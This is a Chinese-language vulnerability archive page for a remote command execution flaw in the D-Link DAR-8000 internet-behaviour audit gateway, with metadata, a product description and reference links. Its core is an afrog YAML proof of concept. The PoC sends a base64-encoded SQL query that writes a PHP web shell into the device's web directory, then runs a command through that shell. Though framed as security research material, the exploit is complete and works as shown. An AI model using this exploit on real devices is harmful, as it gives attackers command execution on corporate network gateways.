---
title: 'dlink-dar-8000-rce: D-Link DAR-8000 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: d-link
product: dlink-dar-8000-rce
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dlink-dar-8000-rce.yaml
biupoc_url: https://poc.biu.life/ti/yKounLjVML4r0Vhe0jXk0D-X9lhmhMsc0rWmGhVWZvn9osxyB0BbvFFmpJIEk6-6VjQn_J7d1f6i8JeaVJrI8Ln3sfvJD8KCI_OlszSGR_HwYQ
references:
- https://nic.seu.edu.cn/info/1047/1307.htm
- https://blog.csdn.net/hot_milk1/article/details/136551696
- https://github.com/adysec/POC/blob/main/wpoc/D-Link/D-Link_DAR-8000%E6%93%8D%E4%BD%9C%E7%B3%BB%E7%BB%9F%E5%91%BD%E4%BB%A4%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(CVE-2023-4542).md
- https://www.venustech.com.cn/new_type/aqtg/20230828/26150.html
- https://www.iotsec-zone.com/article/413
- https://net.jsut.edu.cn/_t149/2023/0911/c2331a168609/page.htm
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/D-Link-DAR-8000-importhtml.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/2401_84520026/article/details/138955783
- https://stack.chaitin.com/vuldb/detail/8af4e617-99d8-45fa-a820-eee489467af3
- https://www.ddpoc.com/DVB-2023-5023.html
- https://www.cvedetails.com/cve/CVE-2023-4542/
- https://github.com/I-Schnee-I/cev/blob/main/D-LINK-DAR-8000-10_rce_importhtml.md
- https://github.com/advisories/GHSA-85cp-hm7f-pwxw
---

# dlink-dar-8000-rce: D-Link DAR-8000 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yKounLjVML4r0Vhe0jXk0D-X9lhmhMsc0rWmGhVWZvn9osxyB0BbvFFmpJIEk6-6VjQn_J7d1f6i8JeaVJrI8Ln3sfvJD8KCI_OlszSGR_HwYQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：dlink-dar-8000-rce
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

D-Link DAR上网行为审计网关可以为企业提供完善的互联网访问行为管理解决方案，全面保护企业的运营效率和信息安全。DAR系列产品提供全面的应用识别和控制能力、精细化的应用层带宽管理能力、分类化的海量URL过滤能力、详尽的上网行为审计能力以及丰富的上网行为报表，从而帮助企业快速构建可视化、低成本以及高效安全的商业网络。D-Link上网行为管理系统存在远程代码执行漏洞，攻击者通过漏洞可以获取服务器权限。mask.style.visibility && title="D-Link"

## PoC

```yaml
id: dlink-dar-8000-rce

info:
  name: D-Link DAR-8000 远程命令执行漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |-
    D-Link DAR上网行为审计网关可以为企业提供完善的互联网访问行为管理解决方案，全面保护企业的运营效率和信息安全。DAR系列产品提供全面的应用识别和控制能力、精细化的应用层带宽管理能力、分类化的海量URL过滤能力、详尽的上网行为审计能力以及丰富的上网行为报表，从而帮助企业快速构建可视化、低成本以及高效安全的商业网络。D-Link上网行为管理系统存在远程代码执行漏洞，攻击者通过漏洞可以获取服务器权限。
    mask.style.visibility && title="D-Link"
  reference:
    - https://mp.weixin.qq.com/s/1iEvtvHJncuYJ316byyf6g
  tags: dlink,rce
  created: 2023/08/13

rules:
  r0:
    request:
      method: GET
      path: /importhtml.php?type=exporthtmlmail&tab=tb_RCtrlLog&sql=c2VsZWN0IDB4M2MzZjcwNjg3MDIwNjU2MzY4NmYyMDczNzk3Mzc0NjU2ZDI4MjQ1ZjUwNGY1MzU0NWIyMjYzNmQ2NDIyNWQyOTNiM2YzZSBpbnRvIG91dGZpbGUgJy91c3IvaGRkb2NzL25zZy9hcHAvaGVsbG9kbGluay5waHAn
    expression: response.status == 200 && response.headers["content-disposition"].contains("attachment;")
  r1:
    request:
      method: POST
      path: /app/hellodlink.php
      body: |
        cmd=id
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_dlink-dar-8000-rce-d-link-dar-8000-远程命令执行漏洞.yaml`](../../pocs/2025/2025_dlink-dar-8000-rce-d-link-dar-8000-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dlink-dar-8000-rce.yaml
- https://nic.seu.edu.cn/info/1047/1307.htm
- https://blog.csdn.net/hot_milk1/article/details/136551696
- https://github.com/adysec/POC/blob/main/wpoc/D-Link/D-Link_DAR-8000%E6%93%8D%E4%BD%9C%E7%B3%BB%E7%BB%9F%E5%91%BD%E4%BB%A4%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(CVE-2023-4542).md
- https://www.venustech.com.cn/new_type/aqtg/20230828/26150.html
- https://www.iotsec-zone.com/article/413
- https://net.jsut.edu.cn/_t149/2023/0911/c2331a168609/page.htm
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/D-Link-DAR-8000-importhtml.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/2401_84520026/article/details/138955783
- https://stack.chaitin.com/vuldb/detail/8af4e617-99d8-45fa-a820-eee489467af3
- https://www.ddpoc.com/DVB-2023-5023.html
- https://www.cvedetails.com/cve/CVE-2023-4542/
- https://github.com/I-Schnee-I/cev/blob/main/D-LINK-DAR-8000-10_rce_importhtml.md
- https://github.com/advisories/GHSA-85cp-hm7f-pwxw
